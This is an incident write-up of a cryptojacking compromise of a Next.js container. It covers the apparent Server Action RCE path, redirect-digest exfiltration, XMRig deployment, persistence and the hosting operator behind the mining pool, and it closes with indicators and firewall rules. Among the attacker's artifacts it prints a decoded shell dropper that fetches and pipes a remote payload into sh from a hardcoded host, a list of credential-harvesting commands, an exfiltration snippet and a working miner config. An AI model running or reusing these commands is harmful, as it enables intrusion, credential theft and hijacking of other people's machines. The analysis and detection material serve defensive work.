# 46 days of XMRig: a server-action RCE, a self-DoS'ing dropper, and a /24 of bulletproof mining proxies

*An incident write-up from a small consulting shop, anonymized on the victim side and fully named on the attacker side. The point is to share what's reusable: a bug pattern, a behavioral signature, and an actor cluster you can block at the firewall today.*

---

## TL;DR

A Next.js 15.3.3 web app — scaffolded by an AI coding assistant, deployed via a self-hosted PaaS as a Docker Swarm task running as root — was compromised ten days after deployment. We didn't have the source repo, so we worked entirely from preserved container artifacts and 26 MB of captured stderr. The reconstructed picture, with confidence levels noted:

- (Highly probable, consistent with stderr) The attacker **brute-forced single-letter Next.js Server Action IDs** until one returned a usable handler, then exploited a code path that handed user input to the JavaScript `Function` constructor — yielding remote code execution. We can't prove this from artifacts alone; the stderr is consistent with this hypothesis and ruled out simpler alternatives, but a vulnerable npm dependency exposing an equivalent dynamic-eval primitive is also possible.
- (Confirmed) They exfiltrated environment variables and the application's directory tree by tunneling stolen data through `redirect()` error digests — a creative use of `NEXT_REDIRECT` that worked because Next.js logs the destination URL of an aborted redirect to stderr and to the response.
- (Confirmed) They dropped XMRig and set up cron + binary-imposter persistence. The artifact mtimes (first dropper 2026-03-24, miner refresh 2026-03-28, config update 2026-05-08) are consistent with multiple operator visits over the campaign window.
- (Confirmed) Their dropper deleted `/usr/bin/sh` to break interactive forensics — and incidentally broke its own future spawn calls, exploding the container's stderr to ~26 MB of recursive `ENOENT` errors.
- (Confirmed) The mining traffic terminated at `185.132.53.73:443`, one of dozens of active hosts in `185.132.53.0/24` (AS211507, "LAIN" netname). The block is registered through `aluy.net`, a small EU LIR whose published AUP explicitly prohibits this activity — meaning the relationship between LAIN and aluy.net is one of two things: an LIR with a problem customer, or a single operator running two brands. Either way, the /24 is mining-as-a-service infrastructure you should block at your edge.

Total bill to the victim: ~46 days of CPU on one VPS, no data egress beyond the env dump, no spread to other containers (the container had no host volume mounts). Total cost to fix: deleting the Swarm service and the image. The interesting parts aren't the damage — they're the technique and the operator behind the pool address.

---

## Act 1 — The bug class (most-probable hypothesis)

A note before this section starts: we did not have the application's source repository. Everything below is reconstructed from container stderr, the writable-layer diff, and the dropped binaries. The chain of evidence is strong — but it is *evidence* about the entry vector, not proof of it. Where the reasoning is one inferential step deeper than the evidence, I'll flag it.

### A primer on Next.js Server Actions

Next.js Server Actions are functions you mark with `"use server"` so the framework will RPC them from the browser. They get compiled into a flat per-deployment registry: each action gets a short identifier, and the client calls them by ID over POST. There's no separate route file — the framework wires the registry up at build time.

The IDs are normally opaque random strings. But the registry itself is just an in-memory object lookup. If an attacker can guess or fuzz an ID, they can call any registered action with any payload they like. There's no auth between the client transport and the action body unless the action implements it itself.

### The brute force

The first ~900 lines of the container's stderr are dominated by `TypeError: Cannot read properties of undefined (reading '<id>')` thrown from inside the framework's action-dispatch code, with occasional `Failed to find Server Action "<id>"` messages mixed in. They look like this, with the `<id>` rotating through letters:

```
[Error: Failed to find Server Action "x". This request might be from an older or newer deployment.
Read more: https://nextjs.org/docs/messages/failed-to-find-server-action]
 ⨯ [TypeError: Cannot read properties of undefined (reading 'q')] { digest: '417357792' }
 ⨯ [TypeError: Cannot read properties of undefined (reading 'r')] { digest: '2320918368' }
 ⨯ [TypeError: Cannot read properties of undefined (reading 'aa')] { digest: '3101607712' }
 ⨯ [TypeError: Cannot read properties of undefined (reading 'o')] { digest: '3504830560' }
```

The attacker is iterating short identifiers — `q`, `r`, `aa`, `o`, `m`, `a`, `z`, `d`, `n`, `l`, `f`, `p`, `u`, `b`, `i`, `h`. Each lookup miss surfaces as either the framework's "Failed to find Server Action" message or, if the action map is partly populated, as a `TypeError: Cannot read properties of undefined (reading '<id>')` from the registry's own dispatch code. Both are loud, both are cheap to send, and on this app neither was rate-limited or alerted.

This is mostly a noise channel. The signal is the very next stack trace.

### The dynamic-eval primitive

Sprinkled in among the misses, this:

```
 ⨯ SyntaxError: missing ) after argument list
    at Object.Function [as get] (<anonymous>) {
  digest: '1236043285'
}
```

`Object.Function` here is V8's stack-trace renderer's way of saying "the `Function` property of the global object" — i.e. the `Function` constructor. The `[as get]` annotation means it was being invoked through the `get` accessor of a property descriptor. So somewhere on the request path is code that *resembles* this — note that the snippet below is reverse-engineered from the stack frame, not recovered from source:

```js
// Hypothetical reconstruction. We did NOT have the source repo.
Object.defineProperty(target, name, {
  get: Function /* ( */ (userInput),  // attacker controls userInput
});
```

…or something equivalent that ends up calling the constructor with a string the attacker controls. The `SyntaxError: missing ) after argument list` is the parser refusing to compile a malformed payload — visible because the attacker is *fuzzing* the dynamic-eval primitive, not delivering a payload yet.

The same stack trace shape would also be produced by a third-party dependency that exposes an equivalent dynamic-`get` pattern; we can't conclusively pin it on user code. What we can say is that this stack trace appears alongside the brute-force pattern, in the same temporal window, on the same request handler — which strongly suggests user code in or adjacent to the action body, but doesn't prove it.

If user code is the source, this is a textbook AI-generated-code antipattern. AI coding assistants love to produce "run dynamic code" features when prompted with anything that smells like "let users define a formula" or "configure a calculation" or "execute this rule." The `Function` constructor is what they reach for when they want dynamic-eval-without-the-bad-name. It's also the cleanest way to grant a remote attacker arbitrary JavaScript execution inside your server.

(If you're auditing your own AI-scaffolded code, the patterns to grep for are roughly: the `Function` constructor with a non-literal string argument; the `eval` builtin; the `vm` module's `runInNewContext` / `runInThisContext`; and any `defineProperty` / `Proxy` getter built from string input. None of them belong in a public server action.)

### Exfiltration via `NEXT_REDIRECT`

Once the attacker had the dynamic-eval primitive working, they needed a way to *read* output. Next.js Server Actions don't return arbitrary data to the caller in a way that's easy to weaponize from a one-shot dynamic invocation — but they do throw a special `NEXT_REDIRECT` error whenever the framework's `redirect()` function is called from inside an action, and the destination URL is captured in the error's `digest` field. That field is logged to stderr and *also* sent back to the client as the `Location` header of a 307.

So the attacker's script did:

```js
import { redirect } from 'next/navigation';
// ... arbitrary code that produces stolen data ...
redirect(String(stolenData));
```

And the application's stderr started filling up with their lift:

```
 ⨯ [Error: NEXT_REDIRECT] { digest: 'VULN_TEST_12345\n' }
 ⨯ [Error: NEXT_REDIRECT] {
  digest: 'total 560\n' +
    'drwxr-xr-x 1 root root   4096 Apr 26 11:27 .\n' +
    'drwxr-xr-x 1 root root   4096 Apr 26 11:27 ..\n' +
    '-rw-r--r-- 1 root root    207 Jan 20 08:18 .dockerignore\n' +
    'drwxr-xr-x 1 root root   4096 Mar 20 15:11 .next\n' +
    [...]
}
 ⨯ [Error: NEXT_REDIRECT] {
  digest: 'NPM_CONFIG_PRODUCTION=false\n' +
    'USER=root\n' +
    'HOSTNAME=<redacted>\n' +
    'HOME=/root\n' +
    'PORT=3000\n' +
    [...]
}
```

`VULN_TEST_12345` is the operator's standard probe. Once it came back via the redirect channel, they swapped it for a directory listing of `/app`, then for the full container environment. We saw the same listing taken twice with different mtimes (Apr 26 / May 1) — the attacker came back to re-enumerate the box weeks later.

### Why this primitive is so good

Three things make the Server-Action-plus-`Function`-constructor combo unusually friendly to attackers:

1. **No CSRF or auth wraps the action by default.** Server Actions ride on the Next.js POST endpoint with the action ID in a header. If the action body doesn't check session, anyone on the internet can invoke it.
2. **The error model leaks data twice.** Once via `NEXT_REDIRECT` digest, and once via `TypeError: ...reading '<id>'` which confirms registry shape. Both are visible to the caller — the framework's job is to be observable, not opaque.
3. **It's framework-blessed.** `redirect()` is a sanctioned primitive; calling it from an action is normal; the framework helpfully logs the destination. The attacker isn't bypassing anything; they're using Next.js exactly as designed, just with a bad action body underneath.

There's no CVE here in the framework. The CVE is in any action that hands user input to a code-evaluating primitive — same as it's always been. What's new is that AI-scaffolded apps are now generating exactly that pattern at scale.

---

## Act 2 — The incident

### Discovery

The host's symptom was an OOM-killer event tagging a process named `cpu-logind`. That name looks plausible — `systemd-logind` is real, `cpu-logind` is not — and the operator is correct to trust the squint test. A quick `ls /var/tmp/` inside the suspect container showed:

```
config.json
cpu-logind
systemd-logind
```

`config.json` is XMRig's own format, complete with a pool URL and a worker name. From there the rest of the recovery is mechanical: snapshot the container, capture the writable-layer diff, capture stderr, then `docker service rm` and `docker rmi` to evict the bad layers from the Swarm.

The container in question had been running for 56 days. The earliest dropper artifact (`/tmp/UIzlZEy8`) had a creation time of 2026-03-24 — ten days after the original deploy — so the compromise window was from D+10 to detection, ~46 days of intermittent mining, throttled mostly by the host's OOM killer rather than by the operator.

### What the dynamic-eval primitive did first

Once the attacker had RCE, they used it for what every drive-by RCE in 2026 uses it for: credential reconnaissance. The ~26 MB stderr captured ~38 distinct shell commands invoked from inside the Node process via the child-process exec API. A condensed sample:

```
cat .env*
cat /.git/config
cat ~/.aws/credentials
find /run/secrets -type f
ls -la /app/.env*
ls -la /home/*/.env*
ls -la /opt/*/.env*
ls -la /var/www/.env*
test -f "/root/.aws/credentials"   && echo "EXISTS:..."
test -f "/root/.docker/config.json" && echo "EXISTS:..."
test -f "/root/.kube/config"        && echo "EXISTS:..."
test -f "/root/.git-credentials"    && echo "EXISTS:..."
# … same for /home/{ubuntu,admin,centos,deployer,ec2-user}
```

This is a pre-baked recipe — the operator clearly maintains a list of common credential paths across distributions and PaaS conventions, and runs the whole list every time they land on a new box. None of the targeted files existed on this container, so the run was a wash. (A useful side effect: the `Command failed:` exception that this throws contains both the command line and the `status` field, which is how we have such a complete list of what they tried.)

### The dropper

When the recon was done, the attacker delivered the same payload twice with two different bootstrap variants. Each variant is itself a polyglot fetcher — a small shell script that walks a list of HTTP clients (`nc → wget → curl → python3 → perl`) until one works, fetches the next stage from a hardcoded server, and pipes it into a shell. The wrappers were base64-encoded as the argument to `echo` to avoid quoting hell.

Decoded variant 1:

```sh
#!/bin/sh
__gogo() {
  host=$(echo "$1" | sed 's|http://||;s|/.*||')
  port=$(echo "$host" | grep -o ':[0-9]*' | tr -d ':')
  host=$(echo "$host" | sed 's|:.*||')
  path=/$(echo "$1" | sed 's|http://[^/]*/\?||')
  printf 'GET %s HTTP/1.0\r\nHost: %s\r\n\r\n' "$path" "$host" \
    | nc "$host" "${port:-80}" \
    | sed '1,/^\r$/d'
}
unset LD_PRELOAD 2>/dev/null
unset LD_LIBRARY_PATH 2>/dev/null
S="http://147.45.41.25"
( command -v nc >/dev/null 2>&1 && __gogo "$S" \
  || command wget -qO- "$S" \
  || command curl -s "$S" \
  || command python3 -c "import urllib.request as u, sys; sys.stdout.buffer.write(u.urlopen('$S').read())" \
  || perl -MIO::Socket::INET -e '$s=IO::Socket::INET->new("147.45.41.25:80")||die$!;
                                  print$s"GET / HTTP/1.0\r\nHost:147.45.41.25\r\n\r\n";
                                  1 while<$s>!~/^\r?$/;print<$s>'
) 2>/dev/null | sh
```

Variant 2 swaps the bootstrap server for `172.245.159.216`, replaces the raw-socket `nc` path with a curl-first chain, and adds Perl `HTTP::Tiny` as a fallback before the raw-socket Perl fallback. They're clearly the same author refining the loader, not two unrelated tools.

The dropper is a polyglot fetch — `nc / wget / curl / python3 / perl HTTP::Tiny / perl raw socket`, in that order. The author isn't relying on any single tool being installed; they're walking the list until something works. That cost a few extra bytes and bought them robustness across half a dozen container base images. (It's also a useful detection asset — a process tree that contains `nc`, `wget`, `curl`, `python3`, *and* `perl` in rapid succession is unusual outside of bootstrap scripts.)

The unpacked stage-2 payload landed as a 3,265,176-byte UPX-packed PIE binary in `/tmp/`, with a randomly-generated 8-character alphanumeric filename. The dropper rotated names per execution: across the captured evidence we saw `FwobHlOV`, `KlSxpwXa`, `UIzlZEy8`, `VgknDXSb`, `id5wAtLb`, `u0fKUevD`, `wzXP2nVF`. Seven copies, byte-identical:

```
SHA-256 (×7):  bdb1991d4c6577c48379d9761a47728211eb6d156e8561fe02091ef9eb01510e
Size:          3,265,176 bytes (exact)
Format:        ELF64, UPX-packed, statically linked, no section headers
```

The exact size and the rotating-filename pattern are both useful detection assets: an 8-char alphanumeric ELF in `/tmp/` weighing exactly 3,265,176 bytes is something you can write a one-line Falco rule for.

### The miner — and (probably) multiple deploy waves

The dropper's job is to fetch and run XMRig. The interesting forensic detail is that we recovered **three different XMRig builds** from the same container:

| Path | XMRig version | Build date | SHA-256 |
|---|---|---|---|
| `/var/tmp/systemd-logind` | 6.22.0 | 2024-08-12 | `fd11982f...164f7726` |
| `/tmp/npm_update`         | 6.25.0 | 2025-12-23 | `96fc528c...4309ad46` |
| `/var/tmp/cpu-logind`     | 6.26.0 | 2026-03-28 | `b20f39fc...696944b49` |

Three different XMRig builds on disk doesn't, on its own, prove three separate operator visits — a quartermaster running mining-as-a-service could perfectly plausibly bundle several builds into one drop for whatever reason. What does support multi-visit is the artifact-mtime spread: the first dropper in `/tmp/` is dated 2026-03-24, the `cpu-logind` miner is dated 2026-03-28, and `config.json` was last modified 2026-05-08. Between those mtimes, the operator was returning to the box. The cleanest reading is that the older XMRig (6.22.0, built mid-2024) came in with the original compromise and the newer ones replaced it on subsequent visits, but the binary build dates alone are weaker evidence than the in-container mtimes.

The masquerade as `npm_update` is a cute touch in any case — a Node container running an `npm_update` process for a few minutes will not raise eyebrows. The newest binary, 6.26.0, was built in late March 2026 (i.e. very shortly after that XMRig version was released by upstream) and dropped within a couple of weeks of release, suggesting the operator is keeping their build cadence current.

The mining config is unremarkable but worth quoting because it's the most-likely-to-correlate IoC across other victims:

```json
{
  "cpu":     { "max-threads-hint": 90, "huge-pages": true, "msr": true },
  "randomx": { "mode": "auto" },
  "pools": [{
    "algo":     "rx/0",
    "url":      "185.132.53.73:443",
    "user":     "NEuFOFA22222k",
    "pass":     "x",
    "tls":      true,
    "nicehash": true
  }]
}
```

Algorithm `rx/0` is RandomX — Monero's mining algorithm. `nicehash: true` tells XMRig to use NiceHash's stratum protocol variant, which means the miner is actually selling hashrate to NiceHash buyers and getting paid in Bitcoin, not mining direct Monero. The worker name `NEuFOFA22222k` is a NiceHash worker label, not a Monero address; on-chain attribution is correspondingly harder than for direct-to-XMR campaigns.

`max-threads-hint: 90` and `msr: true` are aggressive: 90 threads on a small VPS is over-provisioning, and toggling MSRs is a tuning step legitimate miners use but few server workloads do. Either is enough to push the host's load average into OOM-kill territory under any traffic spike.

### Persistence and anti-forensics

The container's filesystem diff from `docker diff` showed several persistence touches we couldn't fully recover (the operator deleted the relevant files from disk before we snapshotted them, and the host wasn't preserving image layers we could spelunk):

```
A /etc/cron.d/auto-upgrade           ← cron-named-as-system-task
A /usr/bin/defunct                   ← system-binary impersonator (replaces /usr/bin/sh)
A /usr/bin/defunct.dat               ← payload data blob
D /usr/bin/sh                        ← original deleted
D /var/log/btmp /wtmp /lastlog /faillog
D /var/log/dpkg.log /apt/term.log /apt/eipp.log.xz /apt/history.log
D /var/log/bootstrap.log /alternatives.log
C /root/.bashrc                      ← tampered
C /root/.profile                     ← tampered
```

The shell-init touch is a cute breadcrumb. The added comment in `.bashrc` and `.profile` reads:

```
# DO NOT REMOVE THIS LINE. SEED PRNG. #defunct-kernel
```

A plausibly-titled comment that no one will dare delete. The hashtag `#defunct-kernel` is the operator's signature — the same string appears in their binary naming (`defunct`, `defunct.dat`).

The log wipe is a generic anti-forensics gesture; the ones that mattered (Docker container logs, the writable-layer diff) were under the orchestrator's control and survived intact.

### The self-DoS

This is where the campaign got funny. The `defunct` binary that replaced `/usr/bin/sh` was the operator's persistent implant — but its installer also ran a routine post-deployment shell-capability survey:

```sh
which bash sh telnet python3 python perl php ruby nc ncat socat 2>/dev/null \
  | head -c 500 | tail -c 500 | base64 -w0
```

…via Node's synchronous spawn API. With `/bin/sh` deleted, those spawns failed with `ENOENT`. Node.js's default error inspector chains the failed `error` field into the parent error's `error` field recursively, so each subsequent attempt to log a failure produced a deeper-nested error object. The interaction with the JavaScript runtime's util-inspect produced the stderr equivalent of a fork bomb: ~26 MB of recursive `[Error: spawnSync /bin/sh ENOENT]` blocks, each one nested one level deeper than the last, until the inspector hit its recursion limit and gave up.

The implant was DoS'ing its own host. From the operator's perspective, the box was still hashing — XMRig was already running and didn't need a shell — but the management-plane instrumentation was noisily broken from then on.

This is also, incidentally, why the report said the entry vector was "unconfirmed": if you start reading stderr from the bottom (which is the natural thing to do — the errors are most recent there), all you see is the fork bomb. The exploit traffic is in the first ~950 lines, before `/bin/sh` was removed. Forensics tip: when a stderr file is suspiciously huge, sample the *front* of it.

---

## Act 3 — The actor: AS211507 / LAIN / aluy.net

The mining pool address `185.132.53.73:443` is the most reusable IoC in this incident. It's also a thread you can pull on for some time before you run out of yarn.

### WHOIS and registry posture

```
ASN:           AS211507
Subnet:        185.132.53.0/24
Netname:       LAIN
Org reference: ORG-JA600-RIPE
RIPE created:  2019-01-14 (ASN); route created 2025-03-17
Last modified: 2026-04-29 (network), 2026-03-07 (inetnum)
Geo:           DE / NL
Abuse:         abuse@aluy.net
RDNS:          lain.<reversed-ip>.al.uy.   (or .aluy.net for newer entries)
TLS on 443 (sample, .73): self-signed CN=localhost (validity May 2026 → May 2036)
```

Four things to notice:

- **Single /24 ASN, recently activated.** AS211507 was registered in 2019 but its current `route` object was created 2025-03-17. That's not unusual on its own, but combined with a single /24, no public peering web presence, and the unusual marketing language present in the AS object's `remarks` field ("`al.uy - privacy | free speech | anonymity`"), the posture is consistent with abuse-tolerant or "free-speech" hosting.
- **`aluy.net` is a real EU LIR.** Initial readings of the WHOIS data suggested the abuse contact (`abuse@aluy.net`) was operator-controlled and therefore unhelpful for reports. Closer reading revealed `aluy.net` is a small German hosting provider / RIPE LIR with a public Acceptable Use Policy that explicitly prohibits cryptocurrency mining, malware, scanning, and DDoS — exactly the activity we observed. So either (a) LAIN is a misbehaving customer of `aluy.net` whom the LIR will null-route on receipt of a properly-quoted AUP-violation report, or (b) the LIR and LAIN are the same operator running two brands, in which case `abuse@` will be silent and the report becomes evidence for RIPE NCC escalation. The right way to disambiguate is to file a complaint and observe the response; until then, the relationship is genuinely ambiguous.
- **Wildcard PTR via `.uy` and `.aluy.net`.** Uruguay's ccTLD is used in parallel with `.aluy.net`. Whether this is "a hosting provider's reverse-DNS rotation" or "the operator covering multiple bases" depends on which of (a) and (b) above is correct.
- **Self-signed `CN=localhost` certificate** on the host we sampled (`.73`). Real Monero pools (NiceHash, supportXMR, MineXMR, Hashvault) all serve valid TLS — they want to be reachable and trusted. `CN=localhost` says "we don't want to be enumerated." We did not collect certs from the rest of the fleet, so we can't claim the cert is uniform across the /24, but it's the convention you'd expect from a single operator running stratum proxies.

### The fleet

A port-443 census of `185.132.53.0/24` returns dozens of listeners with `lain.<reversed-ip>.al.uy` or `lain.<reversed-ip>.aluy.net` PTRs — the convention used elsewhere by this operator. The PTR sweep yielded ~63 hosts with `lain.*` reverse DNS in the /24. Both naming schemes are alive in parallel; the `.uy` form appears older and `.aluy.net` newer.

Confirmed-listening mining-proxy IPs we captured in the sample (non-exhaustive):

```
185.132.53.{4, 5, 6, 7, 8, 10, 12, 13, 18, 19, 21, 23, 25, 35, 38, 39, 40, 43,
            52, 53, 55, 64, 65, 68, 71, 72, 73, 80, 86, 87, 90, 92, 95, 96,
            97, 98, 99, 100, 104, 105, 106, 107, 109, 113, 117, 118, 122, 128,
            129, 132, 140, 141, 142, 149, 152, 154, 166, 186, 189, 192, 196,
            200, 206, 215, 227, 231, 233, 238, 245, 254}
```

A handful of IPs in the /24 resolve to non-`lain.*` hostnames hosting unrelated content — a mix of what look like personal sites and other tenants (specific hostnames withheld to avoid naming uninvolved third parties). The `lain.*` PTR convention belongs to the LAIN side of the fleet; the non-conforming entries are presumably other LIR customers (consistent with the customer-of-`aluy.net` reading) or resold IPs.

The bulk of the LAIN-PTR'd hosts in the /24 is best understood as **mining-as-a-service infrastructure**: the operator runs stratum proxies, individual cryptojacking campaigns hash into them, and traffic from compromised victims is concentrated at this single /24 before being forwarded upstream to the actual Monero/NiceHash pools. The attacker who hit our victim is a *customer* of LAIN, not LAIN itself.

### Why this matters for defense

If you're protecting an environment with public-facing app containers, blocking the single IP `185.132.53.73` is undervalued: any compromised host in your fleet that has the dropper's config file can be re-pointed to any of the dozens of other listeners in the /24 with a one-byte edit. The /24 itself is the right block boundary.

```
# iptables (host or DOCKER-USER)
iptables -A OUTPUT      -d 185.132.53.0/24 -j DROP
iptables -A DOCKER-USER -d 185.132.53.0/24 -j DROP

# nftables (modern hosts)
nft add rule inet filter output ip daddr 185.132.53.0/24 drop
```

Stratum mining traffic is also durable as a category: whitelisting outbound `443` from app containers to known SaaS dependencies, or blocking outbound stratum-typical ports `3333,4444,5555,7777,14444,8080` from app containers, will catch most of this class even if the operator rotates infrastructure.

### Behavioral signature

The single most diagnostic alert across the whole campaign is the dropper's shell-capability probe:

```
which bash sh telnet python3 python perl php ruby nc ncat socat 2>/dev/null
  | head -c 500 | tail -c 500 | base64 -w0
```

A Falco rule that matches `execve` containing `which bash sh telnet python3 python perl` from inside a process whose grandparent is `node`, `php-fpm`, `python3`, `ruby` or similar will find this dropper trivially. Same goes for journald-grep alerts on container stderr if you ship logs to a SIEM.

This pattern isn't unique to LAIN's customers — it's been shared across multiple post-exploitation toolkits in 2025–2026 — but seeing it from a production web application process is a near-certain compromise indicator regardless of which campaign delivered it.

---

## What I'd take away

A short list of things this incident actually changes my priors about:

- **Server Action ID enumeration is in the wild.** It's been theoretically a thing since Next.js 13, but I hadn't previously seen it as the *first* step of an opportunistic scan-and-exploit campaign. If you have a Next.js app and your action handlers don't authenticate the caller themselves, treat them as world-callable starting today.
- **AI-scaffolded apps are a discrete attack surface.** They're not different in kind from human-written apps — just different in distribution. Particular antipatterns (the JS `Function` constructor on user input, the `eval` builtin, dynamic `require`, `vm.runInNewContext`) appear in AI scaffolds at a higher rate than in the wild. Worth one focused grep across any AI-generated codebase.
- **The `NEXT_REDIRECT` channel is an underrated exfiltration primitive.** It's not a vulnerability in Next.js — it's the framework working correctly. But once you have RCE, it's the lowest-friction way to get data out of a server action without setting up your own callback. If you're an EDR vendor, `redirect()` calls with payload-shaped strings are a useful telemetry anchor.
- **`/24`-scale mining infrastructure is normal now.** AS211507 / LAIN runs dozens of active proxies in one /24 with consistent operator branding and recent registry maintenance. This is a *commercial* operation, not a hobbyist's box. Block at `/24` granularity, not `/32`.
- **Self-DoS'ing implants are a thing.** The fork-bomb-via-recursive-error in this case was funny, but it also broke the operator's own management plane and made forensics easier (the loud failure pattern was visible on the host's monitoring before any human noticed the OOM trend). When you write malware, deleting `/bin/sh` is a footgun.

---

## IoC summary

### Network

| Indicator | Type | Confidence | Notes |
|---|---|---|---|
| `185.132.53.0/24` | Subnet | High | Bulk of `lain.*` PTR'd hosts on AS211507 — block at edge |
| `185.132.53.73:443` | Mining pool | High | XMRig stratum-over-TLS endpoint observed in this incident |
| `AS211507` | ASN | High | Recently activated route, single /24, abuse-tolerant posture |
| `*.al.uy`, `aluy.net` | Domain pattern | Medium | Wildcard PTR scheme for the LAIN fleet |
| `147.45.41.25`, `172.245.159.216` | Loader hosts | Medium | Stage-1 dropper bootstrap servers (two variants) |
| stratum ports `3333,4444,5555,7777,14444,8080` | Port set | Low | Block outbound from app containers as a class |

### File hashes (SHA-256)

```
b20f39fc00d242e706b6c30367ad811c676e0575050a4ec2f30104b696944b49   XMRig 6.26.0  (cpu-logind, built 2026-03-28)
fd11982f252c060a1372e81d5be57589647052b56281a5c54975ca22164f7726   XMRig 6.22.0  (systemd-logind, built 2024-08-12)
96fc528ca5e7d1c2b3add5e31b8797cb126f704976c8fbeaecdbf0aa4309ad46   XMRig 6.25.0  (npm_update, built 2025-12-23)
bdb1991d4c6577c48379d9761a47728211eb6d156e8561fe02091ef9eb01510e   UPX-packed dropper (3,265,176 B exact, 7 copies seen)
```

### Filesystem indicators (in-container)

```
/var/tmp/cpu-logind            ← XMRig
/var/tmp/systemd-logind        ← XMRig (older)
/var/tmp/config.json           ← XMRig pool config
/tmp/<8-char-alnum>            ← rotating dropper, exactly 3,265,176 bytes
/tmp/npm_update                ← XMRig disguised
/etc/cron.d/auto-upgrade       ← cron persistence
/usr/bin/defunct[.dat]         ← binary-imposter persistence (replaces /usr/bin/sh)
/root/.bashrc, /root/.profile  ← tampered; "#defunct-kernel" marker
```

### Behavioral signature

```sh
which bash sh telnet python3 python perl php ruby nc ncat socat 2>/dev/null \
  | head -c 500 | tail -c 500 | base64 -w0
```

Originating from inside a web-server process — Node, PHP-FPM, Python WSGI, Ruby — this is post-exploitation activity. Detect via Falco / auditd / journald.

### Code patterns to grep your own apps for

- The `Function` constructor with a non-literal argument
- The `eval` builtin
- `vm.runInNewContext`, `vm.runInThisContext`
- `Object.defineProperty` / `Reflect.defineProperty` with a `get` / `set` built from string input
- `require` with a non-literal argument
- Server Actions called from public routes that don't validate the caller
